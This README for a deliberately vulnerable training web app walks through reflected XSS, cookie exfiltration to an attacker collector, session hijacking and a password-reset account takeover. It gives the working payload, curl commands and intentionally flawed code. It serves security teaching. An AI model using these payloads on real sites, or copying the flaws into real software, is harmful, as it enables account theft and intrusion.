# Harborline Operations Hub — XSS to Account Takeover Lab

A deliberately vulnerable, realistic-looking internal web application that demonstrates the full chain:

**Reflected XSS → Cookie Theft → Session Hijacking → Account Takeover → Password Reset**

Harborline Operations Hub is a fictional operations portal for a freight company. It has a public handbook with searchable playbooks, employee sign-in, a profile page, and an account password form. The application is intentionally small and readable so you can trace each step of the attack, but it is designed to look and behave like a real product rather than a form with a "hack me" button.

All companies, people, email addresses, articles, and procedures in this lab are fictional.

> **Hands-on guide:** Follow the standalone [WALKTHROUGH.md](WALKTHROUGH.md) for a simplified **Burp Suite** walkthrough (Proxy history + Repeater + Decoder, no curl or log parsing). The original curl-based reference walkthrough is also included below in this README.

> [!CAUTION]
> **This is an intentionally vulnerable training environment.**
>
> - **Do not expose this lab beyond your training session.** While it is running, the Cloudflare Quick Tunnel makes it publicly reachable. The tunnel URL is unauthenticated and anyone who has it can access the application.
> - **The lab is ephemeral.** Tear it down immediately after use with `./lab.sh down` or `./lab.sh clean`. Do not leave the tunnel running.
> - **Never run this on a machine with sensitive data.** The container has no isolation beyond Docker, and the application is reachable by anyone with the URL.
> - **The vulnerable code is educational only.** Copying the patterns in this repository into a real project is dangerous.
> - **Use only the demo accounts and fictional data below.** Never enter real passwords, personal information, customer records, or company data.

---

## Quick start

**Requirements:** Docker Engine with Compose v2, Bash, and `curl` or `wget`. `cloudflared` is optional — `lab.sh` downloads the official Linux binary into `./bin/cloudflared` if it is not on `PATH`. Outbound internet access is needed to build the image and open Cloudflare Quick Tunnels.

```bash
git clone https://github.com/Tw0side/resetvuln.git
cd resetvuln

# Build, start the app and request collector, and open both Quick Tunnels
./lab.sh up

# Print the active handbook URL
./lab.sh url

# Follow container logs (including stolen parameters captured by the collector)
./lab.sh logs

# Stop everything but keep the database volume
./lab.sh down

# Full reset: containers, database volume, tunnels, logs, generated files
./lab.sh clean
```

`./lab.sh up` checks that Docker and the ports are free, builds and starts two containers (`web` and `loot`), waits for the app, opens two Cloudflare Quick Tunnels, saves the URLs to `.tunnel_url` and `.loot_url`, and prints both:

```text
Harborline Operations Hub is online

  Handbook     https://<random-words>.trycloudflare.com
  Collector    https://<random-words>.trycloudflare.com

  Demo account  maya.chen@harborline.example / Harborline!2026
```

| Command | What it does |
| --- | --- |
| `./lab.sh up` | Checks prerequisites and ports, builds and starts `web` (8080) and `loot` (9999), waits for readiness, opens the handbook and collector tunnels, prints and saves the URLs. |
| `./lab.sh down` | Kills both tunnels, removes URL/PID files, runs `docker compose down`. The SQLite volume is kept. Logs stay for inspection. |
| `./lab.sh clean` | Everything in `down`, plus `docker compose down -v --remove-orphans`, removes logs, generated URL/PID files, and a `cloudflared` binary that `lab.sh` downloaded. |
| `./lab.sh logs` | Prints tunnel status, the last lines of both tunnel logs, then follows `web` and `loot` container logs. `Ctrl-C` stops following only. |
| `./lab.sh url` | Prints the active handbook tunnel URL, or `No active tunnel. Run ./lab.sh up first.` if it is not running. |

> [!NOTE]
> Cloudflare Quick Tunnels have no uptime guarantee, a 200 concurrent request limit, and no SSE support. The URLs change every time the tunnels restart. If the collector tunnel fails to start, the handbook still comes online; re-run `./lab.sh down && ./lab.sh up` after checking your connection. Only one person at a time should use a shared lab instance.

### Docker + Cloudflare Quick Tunnel environment

The lab is two Docker services plus two host-side Cloudflare Quick Tunnels:

| Component | Runs where | Purpose |
| --- | --- | --- |
| `web` | Docker container (`harborline-web`) | Flask app on port 8080, SQLite in the `portal_data` named volume |
| `loot` | Docker container (`harborline-collector`) | Request collector on port 9999; logs stolen cookies as `[loot] {...}` JSON |
| Handbook tunnel | Host process (`cloudflared`) | `https://*.trycloudflare.com` → `http://localhost:8080` |
| Collector tunnel | Host process (`cloudflared`) | `https://*.trycloudflare.com` → `http://localhost:9999` |

`lab.sh` manages all four for you:

1. Verifies Docker Engine, the Compose v2 plugin, a reachable daemon, and `curl`/`wget`.
2. Checks that ports 8080 and 9999 are free.
3. Finds `cloudflared` on `PATH`; if missing, downloads the official Linux x86_64/arm64
   binary from GitHub Releases into `./bin/cloudflared`.
4. Runs `docker compose up -d --build` and waits for `/healthz`.
5. Starts both tunnels, waits for each `https://*.trycloudflare.com` URL, and saves them
   to `.tunnel_url` and `.loot_url`.

To run the equivalent steps manually:

```bash
# 1. Start the containerized app and collector
docker compose up -d --build
curl -fsS http://localhost:8080/healthz

# 2. In two more terminals, open the public tunnels (install cloudflared first:
#    https://developers.cloudflare.com/cloudflare-one/connections/connect-networks/downloads/)
cloudflared tunnel --url http://localhost:8080    # handbook
cloudflared tunnel --url http://localhost:9999    # collector
```

Prefer the script: it also handles cleanup, stale PIDs, readiness waits, and URL capture.
Both tunnels must stay running for the duration of the session.

### Demo accounts

| Name | Email | Password | Role |
| --- | --- | --- | --- |
| Maya Chen | `maya.chen@harborline.example` | `Harborline!2026` | Operations Lead |
| Daniel Okafor | `daniel.okafor@harborline.example` | `FieldOps!2026` | Billing Analyst |

Maya is the main walkthrough account. The login page shows Maya's sandbox credentials. Passwords are hashed with Werkzeug in the SQLite database.

Students can also create their own throwaway accounts from the **Create one** link on the sign-in page (`/register`). A new account is a regular user row, so it can be stolen and reset exactly like the demo accounts — handy for practicing against a classmate's account. The session cookie is issued once at sign-in and stays the same across refreshes (it is only reissued when the session changes), so a captured cookie remains a stable bearer token.

### Ports and generated files

| Port | Service |
| --- | --- |
| `8080` | Harborline Operations Hub (`web` container) |
| `9999` | Request collector (`loot` container, used to capture stolen cookies) |

`./lab.sh up` exits with a clear error if port 8080 or 9999 is already in use by another process. Generated files are `.tunnel_url`, `.loot_url`, `.tunnel.pid`, `.loot-tunnel.pid`, `.tunnel.log`, `.loot-tunnel.log`, and optionally `bin/cloudflared`. They are ignored by Git. The database lives in the Docker named volume `harborline-lab_portal_data`.

---

## What the app looks like

- **`/search`** — a public operations handbook: hero search, popular topics, ten seeded playbooks, and article pages. The search phrase is reflected into the results heading. Internally it is the XSS injection point; on the surface it looks like ordinary search feedback.
- **`/docs/<id>`** — a readable playbook with owner, review date, body, and related articles.
- **`/login`** — a branded split-screen sign-in page with a clearly marked sandbox demo account.
- **`/profile`** — employee ID card and a password form. The form asks for a new password and confirmation, and nothing else. Internally it is the password-reset flaw.
- **`/safety`** — the "About this environment" page linked from the training banner on every page.

Every page carries a prominent **Training sandbox — Intentionally vulnerable** banner. The demo card and warning page explain that the environment is unsafe; the rest of the interface stays in character as a normal internal product.

### Routes

| Route | Methods | Access | Purpose | Flaw |
| --- | --- | --- | --- | --- |
| `/` | GET | Public | Redirects to `/search` | — |
| `/search` | GET | Public | Handbook search and browsing | Reflected XSS via `q` rendered unescaped |
| `/docs/<id>` | GET | Public | Playbook detail | — |
| `/login` | GET, POST | Public | Sign in | Session cookie has `HttpOnly` disabled |
| `/register` | GET, POST | Public | Create a new sandbox account and sign in | New accounts are full users, so the same attack works against them |
| `/profile` | GET | Signed-in session | Profile and password form | — |
| `/reset-password` | POST | Signed-in session | Change the signed-in user's password | Session alone is sufficient; no current password, CSRF token, email loop, or re-authentication |
| `/logout` | GET | Public | Clear session | — |
| `/safety` | GET | Public | Sandbox warnings | — |
| `/healthz` | GET | Public | Container readiness | — |

The handbook is public so the reflected XSS is directly reachable, just as it would be on a public help center. A victim only needs to be signed in for their browser to hold a session cookie when the crafted link is opened.

---

## Project layout

```text
.
├── AGENT.md                  # Original lab specification
├── README.md                 # This file: warnings, commands, architecture, reference walkthrough
├── WALKTHROUGH.md            # Standalone step-by-step attack walkthrough
├── lab.sh                    # Single entrypoint: up, down, clean, logs, url
├── docker-compose.yml        # web (8080) + loot (9999) services
├── Dockerfile                # Flask image, non-root runtime user
├── requirements.txt          # Flask only
├── .dockerignore
├── .gitignore
├── app/
│   ├── __init__.py
│   ├── app.py                # Routes, session handling, the deliberate flaws
│   ├── content.py            # Fictional seed accounts and playbooks
│   ├── templates/
│   │   ├── base.html
│   │   ├── login.html
│   │   ├── search.html       # Reflected XSS sink: {{ q | safe }}
│   │   ├── document.html
│   │   ├── profile.html      # Password form (new password only)
│   │   ├── safety.html
│   │   └── error.html
│   └── static/
│       ├── style.css
│       └── favicon.svg
└── attacker/
    └── loot_server.py        # Flask request collector; logs requests, returns 1x1 GIF
```

The `loot` service uses the same image as `web` and runs `python attacker/loot_server.py`. It logs every GET request to stdout as a `[loot] {...}` JSON line, including decoded query parameters, the raw query string, source address, and user agent, then answers with a 1x1 transparent GIF. It is the attacker's collection endpoint for the walkthrough.

---

## The vulnerability chain

| Step | Where it happens | Why it works |
| --- | --- | --- |
| 1. Victim signs in | `POST /login` | Flask sets `harborline_session`, a signed cookie containing the user ID and session version. |
| 2. JavaScript can read the cookie | `app.py` config | `SESSION_COOKIE_HTTPONLY = False`. `Secure` and `SameSite=None` are set for the HTTPS tunnel but do not stop JavaScript on the page from reading `document.cookie`. |
| 3. Attacker builds a link | `/search?q=...` | The search term is reflected into the results heading with `{{ q | safe }}`, so a `<script>` tag in `q` runs in the victim's browser on the Harborline origin. |
| 4. Victim opens the link | Victim's browser, signed in | The script reads `document.cookie` and sends it to the attacker's HTTPS collector. The browser is already signed in, so the cookie is present. |
| 5. Attacker reuses the cookie | `GET /profile` | Flask's signed cookie is a bearer credential. Copying its value into a `Cookie` header authenticates the request as Maya. |
| 6. Attacker resets the password | `POST /reset-password` | The handler only checks that the request has a valid session. It accepts JSON or form data, requires no current password and no CSRF token, and changes the password of the user in the session. |
| 7. Account takeover | `POST /login` with the new password | The new password works for the attacker. The old password no longer works. The reset increments `session_version`, so every existing session — including the stolen cookie and the victim's browser — is invalidated. |

### The three flaws in the code

1. **Reflected XSS** — `app/app.py` passes the raw `q` query parameter to the template:

   ```python
   raw_query = request.args.get("q", "")
   results = build_results(raw_query)
   return render_template("search.html", q=raw_query, results=results)
   ```

   `app/templates/search.html` writes it back deliberately as safe HTML:

   ```jinja2
   <h2 id="results-heading" class="results-title">Results for <span class="query-term">{{ q | safe }}</span></h2>
   ```

   The search input's `value="{{ q }}"` is still autoescaped, so the payload does not break the form; it executes from the heading.

2. **JavaScript-readable session cookie** — in `create_app()`:

   ```python
   SESSION_COOKIE_NAME="harborline_session",
   SESSION_COOKIE_HTTPONLY=False,       # VULNERABLE BY DESIGN
   SESSION_COOKIE_SAMESITE="None",
   SESSION_COOKIE_SECURE=True,
   ```

   `Secure` and `SameSite=None` are appropriate for the HTTPS tunnel. The flaw is specifically the missing `HttpOnly` flag, which lets page JavaScript read the cookie. A stolen cookie works against the HTTPS tunnel and is also accepted if a client sends it over HTTP to localhost.

3. **Password change authenticated by cookie alone** — `reset_password()` loads the user from the session (via the `session_version` check in `load_current_user`), then updates that user's password. There is no current-password field in the form and no CSRF token, email confirmation, MFA prompt, or recent-login check anywhere in the route. After updating, it increments `session_version` and clears the current session, so the attacker signs in again with the new password. That keeps the "victim is locked out" outcome realistic: the victim's existing browser session stops working too.

> [!WARNING]
> These are teaching examples of what **not** to do. Real applications should autoescape output, mark session cookies `HttpOnly` (and normally `SameSite=Lax` or `Strict`), use a server-side session store that can be revoked, and require re-authentication plus CSRF protection for sensitive account changes.

---

## Walkthrough: steal a session, take over the account, reset the password

Run all shell commands from the repository root. The commands use `curl`, `grep`, and Docker. You need one browser window (the victim) and one terminal (the attacker). The walkthrough is written for Bash; the lab itself is not affected by which shell you use.

### Step 0 — Start the lab and set up shell variables

```bash
./lab.sh up

TARGET="$(./lab.sh url)"
COLLECTOR="$(cat .loot_url)"

echo "Handbook : $TARGET"
echo "Collector: $COLLECTOR"
```

You should see two different `https://<words>.trycloudflare.com` URLs. If the collector URL is missing, check `.loot-tunnel.log` or run `./lab.sh down && ./lab.sh up`. The rest of the walkthrough depends on both URLs.

Open the handbook URL in a normal browser tab. It opens on the public handbook. You can already see the sign-in link and the training banner.

### Step 1 — Confirm the reflected XSS

The handbook is public, so the payload is visible in the response before anyone signs in:

```bash
curl -sS 'http://localhost:8080/search?q=<script>alert(1)</script>' \
  | grep -o '<script>alert(1)</script>'
```

Output:

```text
<script>alert(1)</script>
```

The angle brackets were not turned into `&lt;` and `&gt;`. In the browser, open `TARGET/search?q=%3Cscript%3Ealert(document.domain)%3C%2Fscript%3E` (or paste the unencoded query into the search box and press Enter). The results heading shows `Results for` followed by blank space because the browser treats the payload as a script tag rather than visible text. Keep the popup blocked or dismiss it — the real payload below runs silently.

Why blank? The template places `{{ q | safe }}` inside the heading, and the browser parses `<script>alert(...)</script>` as executable markup. The same thing would happen with any HTML or JavaScript in `q`.

### Step 2 — Sign in as the victim

In the browser window that will play the victim, click **Sign in** and use Maya's sandbox account:

```text
Email:    maya.chen@harborline.example
Password: Harborline!2026
```

After signing in you land on the handbook and the header shows **Maya Chen · Operations Lead** with a **Sign out** link. Leave this browser window open and signed in for the rest of the attack.

Optional proof that the cookie is readable by JavaScript:

1. Open the browser's developer tools and select the **Console** tab.
2. Type `document.cookie` and press Enter.

You will see something like:

```text
harborline_session=eyJfcGVybWFuZW50Ijp0cnVlLCJ1c2VyX2lkIjoxLCJzZXNzaW9uX3ZlcnNpb24iOjF9.azMtOQ.SuJLMA0VmEMtWT006PvB16_flhY
```

That value would not appear if `HttpOnly` were set. (Do not copy this example value; it is expired. Use the value captured by the collector in Step 4.)

If you want to see the server's cookie header directly:

```bash
curl -sS -D - -o /dev/null -X POST "$TARGET/login" \
  --data-urlencode 'email=maya.chen@harborline.example' \
  --data-urlencode 'password=Harborline!2026' \
  | grep -i '^set-cookie'
```

The response includes `Secure; Path=/; SameSite=None` and **does not include `HttpOnly`**. Every login also creates a new signed session value.

### Step 3 — Build the weaponized link

The payload runs in Maya's signed-in browser, reads `document.cookie`, URL-encodes it, and sends it to the collector tunnel. `mode:'no-cors'` lets the request be sent even though the collector does not return CORS headers that would allow reading the response; the request still arrives and is logged.

```bash
PAYLOAD="<script>fetch('$COLLECTOR/steal?c='+encodeURIComponent(document.cookie),{mode:'no-cors'})</script>"

LINK="$(curl -s -o /dev/null -w '%{url_effective}' \
  -G --data-urlencode "q=$PAYLOAD" "$TARGET/search")"

printf '%s\n' "$LINK"
```

The last command prints one long URL beginning:

```text
https://<handbook>.trycloudflare.com/search?q=%3Cscript%3Efetch%28%27https%3A%2F%2F...
```

The `-G --data-urlencode` trick percent-encodes the payload correctly. That matters because a raw `+` in a query string is decoded as a space, and unencoded `<`, `>`, quotes, and spaces can break the URL when copied. Copy the **entire single line** printed by `printf`.

Optional: start a second terminal and follow the collector live while you perform the next step:

```bash
./lab.sh logs
```

`Ctrl-C` only stops following logs; the lab keeps running.

### Step 4 — Deliver the link to the signed-in victim

Paste the complete link from Step 3 into the address bar of the **same browser window where Maya is signed in**, and press Enter. (Opening it in a different browser profile with no Maya session gives the script no cookie to steal.)

What Maya sees:

- The handbook loads normally on the Harborline tunnel.
- The results heading reads `Results for` followed by empty space (the script tag has no visible text).
- The page may show "0 playbooks" or matching results depending on the payload's effect on the SQL `LIKE` query; the exact result count does not matter.
- No alert appears because the payload does not call `alert()`.

What happens in the background:

1. The browser parses the injected `<script>` in the results heading.
2. It runs `document.cookie`, which returns `harborline_session=...`.
3. It calls `fetch('https://<collector>/steal?c=...', {mode:'no-cors'})`.
4. The collector logs the request and returns a 1x1 GIF.

Now retrieve the cookie from the collector's logs. In the attacker terminal:

```bash
COOKIE="$(docker compose logs --no-color loot 2>/dev/null \
  | grep -oE 'harborline_session=[A-Za-z0-9._-]+' \
  | tail -n 1)"

printf '%s\n' "$COOKIE"
```

The variable contains the full `harborline_session=...` string. If it is empty, the collector did not receive a request; see [Troubleshooting](#troubleshooting). You can also inspect the raw collector event:

```bash
docker compose logs --no-color --tail=10 loot | grep '\[loot\]'
```

Each event is a JSON object. The decoded cookie sits in `params.c`, and the raw query string sits in `query`. For example:

```text
[loot] {"time": "...", "method": "GET", "path": "/steal", "query": "c=harborline_session%3DeyJ...", "params": {"c": ["harborline_session=eyJ..."]}, "remote": "...", "user_agent": "..."}
```

> [!TIP]
> If you re-run the attack or trigger the link twice, `tail -n 1` picks the most recently logged cookie. If you reset Maya's password in Step 6, the cookie from before the reset becomes invalid because all sessions are revoked. Restart from `./lab.sh clean && ./lab.sh up` to begin again with the default password.

### Step 5 — Hijack the session

The attacker does not need Maya's password or access to her browser. The stolen cookie is the entire credential.

Check the profile with the stolen cookie:

```bash
curl -s -o /dev/null -w 'profile HTTP %{http_code}\n' \
  -H "Cookie: $COOKIE" "$TARGET/profile"

curl -s -H "Cookie: $COOKIE" "$TARGET/profile" \
  | grep -oE 'Maya Chen|Operations Lead|maya\.chen@harborline\.example' \
  | sort -u
```

Expected:

```text
profile HTTP 200
Maya Chen
Operations Lead
maya.chen@harborline.example
```

The attacker is now acting as Maya. Compare this with a request without the cookie:

```bash
curl -s -o /dev/null -w 'no cookie HTTP %{http_code} -> %{redirect_url}\n' "$TARGET/profile"
```

```text
no cookie HTTP 302 -> https://<handbook>.trycloudflare.com/login?next=/profile
```

### Step 6 — Reset Maya's password using only the stolen session

`POST /reset-password` accepts a form submission (new password plus confirmation) or JSON. The attacker sends JSON with the stolen cookie and no other authentication:

```bash
curl -sS -i -X POST "$TARGET/reset-password" \
  -H "Cookie: $COOKIE" \
  -H 'Content-Type: application/json' \
  -H 'Accept: application/json' \
  --data '{"new_password":"Harborline-Reset-2027!"}'
```

Expected response (header order and expiry formatting may vary):

```text
HTTP/2 200
content-type: application/json
set-cookie: harborline_session=; Expires=Thu, 01 Jan 1970 00:00:00 GMT; Max-Age=0; Secure; Path=/; SameSite=None

{"ok":true,"message":"Password updated. Sign in again with your new password."}
```

Notes:

- There is **no** `current_password`, email token, MFA code, or CSRF token in the request.
- The fresh expiry on `harborline_session` clears the attacker's cookie because the handler ends all sessions by design after a password change.
- The password is updated in SQLite immediately; no email is sent.

Without the cookie, the same request is rejected:

```bash
curl -sS -i -X POST "$TARGET/reset-password" \
  -H 'Content-Type: application/json' \
  -H 'Accept: application/json' \
  --data '{"new_password":"Nope-Nope-123"}'
```

```text
HTTP/2 401
content-type: application/json

{"ok":false,"error":"Your session has ended. Sign in again to update your password."}
```

A signed-in cookie with a password shorter than 8 characters returns `400` with a validation message. That is only a length check, not an authentication check.

### Step 7 — Confirm the takeover and the lockout

The password is now `Harborline-Reset-2027!`. The old cookie and the old password no longer work, and the new password does.

```bash
NEW_PASSWORD='Harborline-Reset-2027!'

# The stolen cookie was invalidated when the password changed
curl -s -o /dev/null -w 'old stolen cookie: HTTP %{http_code} -> %{redirect_url}\n' \
  -H "Cookie: $COOKIE" "$TARGET/profile"

# Maya's old password is rejected (200 = login form shown again with an error)
curl -s -o /dev/null -w 'old password: HTTP %{http_code}\n' \
  -X POST "$TARGET/login" \
  --data-urlencode 'email=maya.chen@harborline.example' \
  --data-urlencode 'password=Harborline!2026'

# The attacker's new password succeeds (302 = redirect after login)
curl -s -o /dev/null -w 'new password: HTTP %{http_code}\n' \
  -c /tmp/attacker.cookies \
  -X POST "$TARGET/login" \
  --data-urlencode 'email=maya.chen@harborline.example' \
  --data-urlencode "password=$NEW_PASSWORD"

# The attacker's new session can open Maya's profile
curl -s -b /tmp/attacker.cookies "$TARGET/profile" | grep -o 'Maya Chen' | head -n 1
```

Expected:

```text
old stolen cookie: HTTP 302 -> https://<handbook>.trycloudflare.com/login?next=/profile
old password: HTTP 200
new password: HTTP 302
Maya Chen
```

You can also finish in the browser:

1. In Maya's original browser, open `TARGET/profile`. It redirects to the sign-in page because her session was revoked by the password change.
2. Try to sign in with `Harborline!2026`. You get "We couldn't sign you in with those details."
3. Sign in with `Harborline-Reset-2027!`. You land on the handbook and can open **My profile** again.

Maya is locked out until she learns the new password. In a real incident this is the point where the account is taken over; here it is the end of the lab.

### Step 8 — Tear down and reset

```bash
# Stop the containers and close both public tunnels; keep the DB for inspection
./lab.sh down

# Or return the lab to a clean state: containers, volume, logs, tunnels, downloaded binary
./lab.sh clean
```

`down` keeps the changed Maya password in the database volume, so the next `up` still expects the attacker's new password. `clean` deletes the volume; the next `up` recreates Maya with the original `Harborline!2026` password. Tear down as soon as your session ends.

---

## Verification checklist

These are the checks from `AGENT.md`, with the commands used to confirm this build. Run `./lab.sh clean && ./lab.sh up` first if you have already changed Maya's password.

| Check | Command | Expected |
| --- | --- | --- |
| Reflected XSS is unescaped | `curl -s 'http://localhost:8080/search?q=<script>alert(1)</script>' \| grep -c '<script>alert(1)</script>'` | `1` |
| Session cookie is not `HttpOnly` | `curl -sS -D - -o /dev/null -X POST http://localhost:8080/login --data-urlencode 'email=maya.chen@harborline.example' --data-urlencode 'password=Harborline!2026' \| grep -i '^set-cookie'` | Header present, without `HttpOnly`; includes `Secure`, `SameSite=None` |
| Valid cookie changes the password | Step 6 request above | `HTTP 200`, `{"ok":true,...}`; old password fails, new password succeeds |
| No cookie is rejected | Step 6 request without `Cookie` header | `HTTP 401` JSON error (or `401` HTML if you request HTML) |
| `up` prints a tunnel URL | `./lab.sh up` | Prints `https://<random>.trycloudflare.com` for the handbook and collector |
| `url` returns the active URL | `./lab.sh url` | Same handbook URL |
| `clean` removes everything | `./lab.sh clean` then check | No lab containers, volume, tunnel processes, URL/PID/log files, or downloaded binary |

Useful cleanup checks:

```bash
docker compose ps -a
docker volume ls | grep harborline-lab || true
pgrep -af 'cloudflared tunnel' || true
ls -la .tunnel_url .loot_url .tunnel.pid .loot-tunnel.pid .tunnel.log .loot-tunnel.log 2>/dev/null || true
```

After `./lab.sh clean`, all of those checks should show no lab container, no `harborline-lab_portal_data` volume, no matching tunnel process, and no generated files.

---

## How the tunnel and cookie settings fit together

- `./lab.sh up` starts `cloudflared tunnel --url http://localhost:8080` and saves the assigned `https://*.trycloudflare.com` URL to `.tunnel_url`.
- It starts a second tunnel for `http://localhost:9999` and saves that URL to `.loot_url`. The payload uses the HTTPS collector URL so the browser does not block it as mixed content on the HTTPS handbook.
- Cloudflare terminates HTTPS and forwards plain HTTP to the containers. `SESSION_COOKIE_SECURE=True` and `SESSION_COOKIE_SAMESITE=None` are valid because the browser sees HTTPS. On `http://localhost:8080`, current Chrome/Chromium also treats localhost as a trustworthy origin and accepts the Secure cookie; use the tunnel URL if your browser refuses.
- `SESSION_COOKIE_HTTPONLY=False` is what makes the cookie readable through `document.cookie`. The cookie is signed, so the attacker cannot forge a different user ID, but the signature does not matter here: they stole a valid cookie and replay it unchanged.

### Why `down` and `clean` differ

- `docker compose down` stops and removes containers and the Compose network, but leaves the named volume `harborline-lab_portal_data` with the SQLite file. This lets you inspect a changed password or captured state after stopping the app.
- `docker compose down -v` also removes that volume. `clean` also deletes logs, URL/PID files, and removes `./bin/cloudflared` when `lab.sh` was the one that downloaded it (tracked by `bin/.downloaded-by-lab`).

---

## Troubleshooting

| Symptom | Likely cause and fix |
| --- | --- |
| `Port 8080 is already in use` or `Port 9999 is already in use` | Another process (or an old lab started from a different checkout) is listening. Find it with `ss -ltnp \| grep -E ':(8080\|9999)'` or `lsof -iTCP:8080 -sTCP:LISTEN`, stop it, and run `./lab.sh up` again. |
| `Docker is not installed` / `daemon is not reachable` | Start Docker Desktop or the Docker service, wait for it to finish starting, and run `./lab.sh up` again. Compose v2 (`docker compose`, not `docker-compose`) is required. |
| `Could not start the Cloudflare Quick Tunnel` | Outbound access to Cloudflare or `api.trycloudflare.com` is blocked, or Quick Tunnels are temporarily rate-limited. Check `.tunnel.log` and retry. The script tears down the partially started lab on this path. |
| Collector line says `(unavailable — see .loot-tunnel.log)` | The handbook is up but the second tunnel failed. Check `.loot-tunnel.log`, then run `./lab.sh down && ./lab.sh up`. |
| `./lab.sh url` says `No active tunnel` | The tunnel process died or the lab was never started. Run `./lab.sh up`; it clears leftovers and starts fresh. |
| `COOKIE` is empty after Step 4 | The collector received no request. Make sure you opened the link in the same browser where Maya is signed in, used the complete encoded `LINK` from `printf`, and that `$COLLECTOR` is the current `.loot_url`. Check `docker compose logs --no-color --tail=20 loot` and the browser's Network tab for a request to `/steal`. |
| `document.cookie` is empty in the console | You are not signed in on that exact origin. Sign in at `$TARGET/login`, not at a different localhost URL or a different tunnel hostname. |
| Reset returns `401` | No session cookie was sent, the cookie is from an earlier password reset, or the signed-in session expired. Start clean with `./lab.sh clean && ./lab.sh up` and repeat the walkthrough. |
| Reset returns `400` | The new password is fewer than 8 characters, longer than 128, or the confirmation field in a form post does not match. |
| Browser shows "site can't be reached" or a Cloudflare error | Quick Tunnels are ephemeral. Run `./lab.sh url`; if it fails, restart with `./lab.sh down && ./lab.sh up` and use the new URLs. |
| Build fails fetching packages | Docker needs outbound network access to pull `python:3.12-slim` and install Flask. Check connectivity/proxy settings, then retry `./lab.sh up`. |
| Logs look noisy or colored | `lab.sh logs` follows both container logs. Use `docker compose logs --no-color loot` for clean collector JSON lines, and `Ctrl-C` to stop following. |

To recover from a wedged tunnel or a partially started run, always run `./lab.sh down` (or `./lab.sh clean`) before trying again.

---

## Limitations and lab notes

- The web app runs on Flask's built-in development server inside the container. That is fine for a short training session but is not a production server.
- Quick Tunnels are best-effort and have no uptime guarantee, a 200 concurrent request limit, and no SSE support.
- The app is single-tenant and has no rate limiting or lockout, so anyone with the tunnel URL can sign in with the demo credentials or interact with the shared state. Use it alone, or coordinate with your training group.
- The database is one SQLite file in a Docker volume, created and seeded on first start. `clean` is the reset button.
- `attacker/loot_server.py` is a deliberately simple collector for the lab. It stores nothing on disk; captured values are visible in `docker compose logs loot`.
- The vulnerable patterns are confined to this training app. Never carry `| safe` on user input, `SESSION_COOKIE_HTTPONLY=False`, session-only password changes, or the collector into real software.
